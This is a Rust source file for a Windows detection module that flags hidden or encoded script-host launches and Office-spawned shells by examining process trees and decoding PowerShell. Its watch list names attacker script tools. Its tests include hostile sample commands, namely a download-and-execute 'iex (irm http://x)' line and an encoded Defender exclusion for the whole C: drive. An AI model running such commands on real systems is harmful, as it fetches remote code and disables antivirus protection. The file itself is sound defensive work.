//! SILENT SCRIPTS: script hosts started hidden / encoded / downloading code
//! (PowerShell -w hidden -enc, IEX downloads, mshta javascript:, regsvr32 /i:http, certutil -urlcache,
//! wscript running a script from Temp ...) and Office / PDF readers starting a shell (macro malware).
//! Each new process is looked at once, with its EVENT TREE: which program started it, which started
//! that one, and what an encoded command really says. That decides alert or quiet. Nothing is stopped.

use crate::detectors::etw;
use crate::detectors::procs::{self, Proc};
use crate::detectors::{reg, starter};
use crate::modules::Ctx;
use angel_core::alert::{Alert, Category, Severity};
use angel_core::detect;
use angel_core::proto::ScriptEvent;
use angel_core::win;
use std::collections::HashMap;
use std::time::{Duration, Instant};

const DOC_APPS: &[&str] = &["winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "msaccess.exe", "mspub.exe", "onenote.exe", "visio.exe", "acrord32.exe", "acrobat.exe", "foxitpdfreader.exe", "hwp.exe", "wordpad.exe"];
const WATCH: &[&str] = &["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe", "bitsadmin.exe", "msiexec.exe", "wmic.exe", "forfiles.exe"];

/// Makers whose programs run hidden / encoded scripts as their normal job. Only a VALID digital
/// signature counts, never the file name, and what the script SAYS is judged all the same.
const KNOWN_LAUNCHERS: &[&str] = &["Anthropic, PBC"];

fn clip(s: &str, n: usize) -> String {
    if s.chars().count() <= n {
        s.to_string()
    } else {
        format!("{}...", s.chars().take(n).collect::<String>())
    }
}

/// One process in the event tree.
#[derive(Clone, Debug, PartialEq, serde::Serialize, serde::Deserialize)]
pub struct Node {
    pub pid: u32,
    pub ppid: u32,
    pub name: String,
    pub path: Option<String>,
}

/// What ANGEL decided about one script start.
#[derive(Debug)]
pub enum Verdict {
    /// nothing hidden, encoded or dangerous
    Normal,
    /// hidden / encoded, but a known signed program started it and its text is harmless: written down, no alert
    Explained(String),
    Alert(Severity, String, Vec<String>),
}

/// The known, signed program behind this script, if only real Windows shells sit in between
/// (known app > stranger.exe > powershell is NOT trusted). `chain`: the parent first.
fn known_launcher(chain: &[Node], signer: impl Fn(&str) -> Option<String>) -> Option<String> {
    for n in chain {
        let path = n.path.as_deref()?;
        if signer(path).is_some_and(|s| KNOWN_LAUNCHERS.contains(&s.as_str())) {
            return Some(n.name.clone());
        }
        if !(detect::attacker_tool(&n.name) && detect::protected_location(path)) {
            return None;
        }
    }
    None
}

fn valid_signer(path: &str) -> Option<String> {
    match win::signature_cached(path) {
        win::Sig::Valid(s) => Some(s),
        _ => None,
    }
}

/// Judge one script start from its command line, its decoded text and who started it.
pub fn judge(name: &str, cmd: &str, parent: &str, launcher: Option<&str>) -> Verdict {
    let n = name.to_ascii_lowercase();
    let from_doc = DOC_APPS.contains(&parent.to_ascii_lowercase().as_str());
    let risk = detect::script_risk(cmd);
    if risk.is_none() && !from_doc {
        return Verdict::Normal;
    }
    let (mut crit, why) = risk.unwrap_or((false, vec![]));
    let encoded = why.iter().any(|w| w.contains("ENCODED"));
    let decoded = detect::decode_encoded(cmd);
    let inside = decoded.as_deref().map(detect::script_text_risk).unwrap_or_default();
    // hidden / encoded is only HOW it runs; everything else is WHAT it does
    let only_how = why.iter().all(|w| w.contains("ENCODED") || w.contains("HIDDEN") || w.contains("script policy"));
    let readable = !encoded || decoded.is_some();
    if let Some(l) = launcher {
        if !from_doc && only_how && readable && inside.is_empty() {
            return Verdict::Explained(format!("{l} (known maker, valid signature) started it, and what it says is not dangerous"));
        }
    }
    let mut why: Vec<String> = why.into_iter().map(String::from).collect();
    if !inside.is_empty() {
        crit = true;
        why.extend(inside.iter().map(|w| format!("inside the encoded text: {w}")));
    } else if encoded && !readable {
        why.push("the encoded text could not be read".into());
    }
    let headline = if from_doc {
        why.insert(0, format!("{parent} (a document) started {n}: the classic macro-malware move"));
        format!("A document opened {n} through {parent}")
    } else if why.iter().any(|w| w.contains("HIDDEN") || w.contains("ENCODED")) {
        format!("Hidden script running: {n}")
    } else {
        format!("Suspicious script running: {n}")
    };
    Verdict::Alert(if crit || from_doc { Severity::Critical } else { Severity::High }, headline, why)
}

/// Who started it: the parent first, then its parent ... (at most 12 steps).
pub fn chain(table: &HashMap<u32, Node>, pid: u32, ppid: u32) -> Vec<Node> {
    let mut out: Vec<Node> = vec![];
    let mut child_born = win::process_started(pid);
    let mut next = ppid;
    while out.len() < 12 && next > 4 && next != pid && !out.iter().any(|n| n.pid == next) {
        let born = win::process_started(next);
        if let (Some(p), Some(c)) = (born, child_born) {
            if p > c {
                break; // born after its "child": the real parent is gone and its number was reused
            }
        }
        let Some(n) = table.get(&next).cloned().or_else(|| win::process_path(next).map(|p| Node { pid: next, ppid: 0, name: win::file_name(&p), path: Some(p) })) else { break };
        child_born = born.or(child_born);
        next = n.ppid;
        out.push(n);
    }
    out
}

/// Every running process, for the event tree.
pub fn table() -> HashMap<u32, Node> {
    procs::snapshot().into_values().map(|p| (p.pid, Node { pid: p.pid, ppid: p.ppid, path: win::process_path(p.pid), name: p.name })).collect()
}

/// Judge a start with its whole event tree (`ch`: the parent first). `creator` = the process that really made it (0 = unknown).
pub fn study(ch: &[Node], pid: u32, ppid: u32, creator: u32, name: &str, cmd: &str) -> (Verdict, ScriptEvent) {
    let parent = ch.first().map(|n| n.name.clone()).unwrap_or_default();
    let lied = creator != 0 && creator != ppid;
    let launcher = if lied { None } else { known_launcher(ch, valid_signer) };
    // Python, node and bash are listed, not judged
    let v = if is_watched(name) { judge(name, cmd, &parent, launcher.as_deref()) } else { Verdict::Normal };
    let mut tree: Vec<String> = ch.iter().rev().map(|n| n.name.clone()).collect();
    tree.push(name.to_string());
    let (verdict, why) = match &v {
        Verdict::Normal if !is_watched(name) => (0, "Only listed: ANGEL does not judge this kind of program here".to_string()),
        Verdict::Normal => (0, "Nothing hidden, encoded or dangerous in it".to_string()),
        Verdict::Explained(w) => (1, w.clone()),
        Verdict::Alert(_, _, w) => (2, w.join("; ")),
    };
    let (app, app_path, mut reason) = starter::describe(&starter::app_of(ch, starter::genuine));
    if lied {
        reason = format!("CAREFUL: it names a false starter. {reason}");
    }
    let ev = ScriptEvent {
        time: chrono::Local::now().to_rfc3339(),
        program: name.to_string(),
        pid,
        cmd: clip(cmd, 600),
        decoded: detect::decode_encoded(cmd).map(|d| clip(d.trim(), 1500)),
        tree,
        verdict,
        why,
        app,
        app_path,
        reason,
        inner: starter::inner(cmd).map(|c| clip(&c, 1500)),
    };
    (v, ev)
}

struct Seen {
    recent: HashMap<String, Instant>, // same starter + command line: one alert per 10 min
}

pub fn is_watched(name: &str) -> bool {
    WATCH.contains(&name.to_ascii_lowercase().as_str())
}

fn handle(ctx: &Ctx, seen: &mut Seen, table: &HashMap<u32, Node>, me: &Node, creator: u32, cmd: &str) {
    let session = starter::is_session(&me.name);
    if !is_watched(&me.name) && !session {
        return;
    }
    let (pid, ppid, name) = (me.pid, me.ppid, me.name.as_str());
    let mut ch = chain(table, pid, ppid);
    if let Some(sh) = ctx.shared() {
        let mut o = sh.origins.lock().unwrap_or_else(|e| e.into_inner());
        ch = o.complete(pid, ch, win::process_started);
        if let Some(born) = win::process_started(pid).filter(|_| session) {
            o.note(pid, born, ch.clone());
        }
    }
    // the helpers (bash, node ...) start by the hundred: they show while they run, only Python is kept
    if !is_watched(name) && !name.to_ascii_lowercase().starts_with("py") {
        return;
    }
    let (v, ev) = study(&ch, pid, ppid, creator, name, cmd);
    let (tree, decoded) = (ev.tree.join(" > "), ev.decoded.clone());
    if let Some(sh) = ctx.shared() {
        sh.note_script(ev); // the event page shows every decision, the quiet ones too
    }
    let Verdict::Alert(sev, head, why) = v else { return };
    // same command from another starter is another event
    let key = format!("{}|{}", ch.first().map(|n| n.path.clone().unwrap_or(n.name.clone())).unwrap_or_default(), cmd).to_ascii_lowercase();
    if seen.recent.get(&key).is_some_and(|t| t.elapsed() < Duration::from_secs(600)) {
        return;
    }
    seen.recent.retain(|_, t| t.elapsed() < Duration::from_secs(600));
    seen.recent.insert(key, Instant::now());
    let ppath = ch.first().and_then(|n| n.path.clone()).unwrap_or_else(|| "a program that is already gone".into());
    let mut d = format!("Event tree: {tree}. Command: {}. ", clip(cmd, 400));
    if let Some(t) = decoded {
        d += &format!("What it really says: {}. ", clip(&t, 500));
    }
    d += &format!("Started by: {ppath} (pid {ppid}). ");
    if creator != 0 && creator != ppid {
        d += &format!("Its listed parent is not the one that made it: process {creator} did. ");
    }
    d += &format!("Why it matters: {}. Malware uses this to run code you never see. ANGEL did not stop it.", why.join("; "));
    let mut al = Alert::new(Category::SilentScript, sev, head).detail(d);
    let sys = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
    let path = me.path.clone().or_else(|| win::process_path(pid)).or_else(|| {
        // already gone: the script hosts live in System32
        let p = format!(r"{sys}\System32\{name}");
        std::path::Path::new(&p).exists().then_some(p)
    });
    al = match path {
        Some(path) => al.program(&win::program_info(&path), pid),
        None => al.process(name.to_string()).pid(pid),
    };
    // the kernel told the exact command and starters: keep them, the process may be gone in a moment
    crate::evidence::of_process(&mut al, &ch, me, cmd);
    if creator != 0 && creator != ppid {
        al.add_evidence("False starter", format!("The listed parent is {ppid}, but process {creator} really made it."));
    }
    ctx.report(al);
}

/// Sessions that already run when ANGEL starts: write down what can still be seen.
fn note_running(ctx: &Ctx, known: &HashMap<u32, Node>) {
    let Some(sh) = ctx.shared() else { return };
    let mut o = sh.origins.lock().unwrap_or_else(|e| e.into_inner());
    for n in known.values().filter(|n| starter::is_session(&n.name)) {
        if let Some(born) = win::process_started(n.pid) {
            let ch = o.complete(n.pid, chain(known, n.pid, n.ppid), win::process_started);
            o.note(n.pid, born, ch);
        }
    }
}

pub fn run(ctx: &Ctx) {
    let mut seen = Seen { recent: HashMap::new() };
    // live kernel events: every start with its command line, even 50 ms processes
    if let Some((_watch, rx)) = etw::start() {
        let mut known = table();
        note_running(ctx, &known);
        let mut saved = Instant::now();
        loop {
            if saved.elapsed() > Duration::from_secs(20) {
                saved = Instant::now();
                if let Some(sh) = ctx.shared() {
                    sh.origins.lock().unwrap_or_else(|e| e.into_inner()).save(&sh.opts.data);
                }
            }
            match rx.recv_timeout(Duration::from_millis(300)) {
                Ok(s) => {
                    let path = win::process_path(s.pid);
                    // the kernel keeps only 15 characters of the name: take the real one when possible
                    let name = if s.image.len() >= 14 { path.as_deref().map(win::file_name).unwrap_or(s.image.clone()) } else { s.image.clone() };
                    if known.len() > 50_000 {
                        known = table();
                    }
                    let me = Node { pid: s.pid, ppid: s.ppid, name, path };
                    known.insert(s.pid, me.clone());
                    handle(ctx, &mut seen, &known, &me, s.creator, &s.cmd);
                }
                Err(std::sync::mpsc::RecvTimeoutError::Timeout) => {}
                Err(_) => break, // session stopped by someone: fall back to polling
            }
            if ctx.stopping() {
                return;
            }
        }
    }
    // fallback: snapshot every 0.7 s (misses processes that live less than that)
    let mut prev: HashMap<u32, Proc> = procs::snapshot();
    loop {
        if !ctx.wait(Duration::from_millis(700)) {
            return;
        }
        let cur = procs::snapshot();
        let fresh: Vec<&Proc> = cur.values().filter(|p| !prev.contains_key(&p.pid) && (is_watched(&p.name) || starter::is_session(&p.name))).collect();
        if !fresh.is_empty() {
            let known = table();
            for p in fresh {
                let Some(cmd) = reg::command_line(p.pid) else { continue };
                let me = Node { pid: p.pid, ppid: p.ppid, name: p.name.clone(), path: win::process_path(p.pid) };
                handle(ctx, &mut seen, &known, &me, 0, &cmd);
            }
        }
        prev = cur;
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const WHOAMI: &str = "dwBoAG8AYQBtAGkA";

    fn alert(v: Verdict) -> (Severity, String, Vec<String>) {
        match v {
            Verdict::Alert(s, h, w) => (s, h, w),
            v => panic!("expected an alert, got {v:?}"),
        }
    }

    /// UTF-16LE base64, like PowerShell wants it
    fn enc(s: &str) -> String {
        const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let b: Vec<u8> = s.encode_utf16().flat_map(|w| w.to_le_bytes()).collect();
        let mut o = String::new();
        for c in b.chunks(3) {
            let v = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
            for i in 0..4 {
                o.push(if i <= c.len() { T[(v >> (18 - 6 * i) & 63) as usize] as char } else { '=' });
            }
        }
        o
    }

    #[test]
    fn hidden_and_document_scripts() {
        let (s, h, _) = alert(judge("powershell.exe", "powershell -w hidden -enc UwB0AGEA", "explorer.exe", None));
        assert_eq!(s, Severity::Critical);
        assert!(h.contains("Hidden"));
        assert_eq!(alert(judge("cmd.exe", "cmd /c echo hi", "WINWORD.EXE", None)).0, Severity::Critical);
        assert!(matches!(judge("powershell.exe", "powershell -NoProfile -Command Get-Date", "explorer.exe", None), Verdict::Normal));
        assert!(matches!(judge("cmd.exe", "cmd.exe /c dir", "explorer.exe", None), Verdict::Normal));
    }

    #[test]
    fn a_known_launcher_is_explained_only_when_the_text_is_harmless() {
        assert_eq!(enc("whoami"), WHOAMI);
        let ok = format!("pwsh.exe -NoProfile -EncodedCommand {WHOAMI}");
        assert!(matches!(judge("pwsh.exe", &ok, "claude.exe", Some("claude.exe")), Verdict::Explained(_)));
        // the same command from a stranger: alert
        assert!(matches!(judge("pwsh.exe", &ok, "x.exe", None), Verdict::Alert(..)));
        // the known launcher does not excuse dangerous text, hidden inside or in the open
        let c = format!("pwsh.exe -NoProfile -EncodedCommand {}", enc("Add-MpPreference -ExclusionPath C:\\"));
        let (s, _, w) = alert(judge("pwsh.exe", &c, "claude.exe", Some("claude.exe")));
        assert_eq!(s, Severity::Critical);
        assert!(w.iter().any(|w| w.contains("inside the encoded text")), "{w:?}");
        assert!(matches!(judge("pwsh.exe", "pwsh -w hidden -c iex (irm http://x)", "claude.exe", Some("claude.exe")), Verdict::Alert(..)));
        // unreadable = not explained
        assert!(matches!(judge("pwsh.exe", "pwsh -enc !!!!", "claude.exe", Some("claude.exe")), Verdict::Alert(..)));
        // a document is never explained
        assert!(matches!(judge("pwsh.exe", &ok, "WINWORD.EXE", Some("claude.exe")), Verdict::Alert(..)));
    }

    #[test]
    fn only_a_signature_makes_a_launcher_known() {
        let n = |name: &str, path: &str| Node { pid: 1, ppid: 0, name: name.into(), path: Some(path.into()) };
        let sig = |p: &str| if p.contains("real") { Some("Anthropic, PBC".to_string()) } else { Some("Someone Else".into()) };
        let claude = n("claude.exe", r"C:\Users\a\AppData\real\claude.exe");
        let fake = n("claude.exe", r"C:\Users\a\AppData\Temp\claude.exe");
        let cmd = n("cmd.exe", r"C:\Windows\System32\cmd.exe");
        let cmd_fake = n("cmd.exe", r"C:\Users\a\cmd.exe");
        let evil = n("evil.exe", r"C:\Users\a\evil.exe");
        assert!(known_launcher(&[claude.clone()], sig).is_some());
        assert!(known_launcher(&[cmd.clone(), claude.clone()], sig).is_some());
        assert!(known_launcher(&[fake], sig).is_none(), "the name alone proves nothing");
        assert!(known_launcher(&[evil, claude.clone()], sig).is_none(), "a stranger in between");
        assert!(known_launcher(&[cmd_fake, claude], sig).is_none(), "a fake shell in between");
        assert!(known_launcher(&[cmd], sig).is_none());
        assert!(known_launcher(&[], sig).is_none());
    }

    #[test]
    fn a_false_parent_is_never_trusted() {
        // creator 77 made it but the listed parent is another process: no launcher is accepted
        let me = std::process::id();
        let (v, _) = study(&chain(&table(), 0x7FFF_FFF0, me), 0x7FFF_FFF0, me, 77, "pwsh.exe", &format!("pwsh.exe -enc {WHOAMI}"));
        assert!(matches!(v, Verdict::Alert(..)));
    }
}
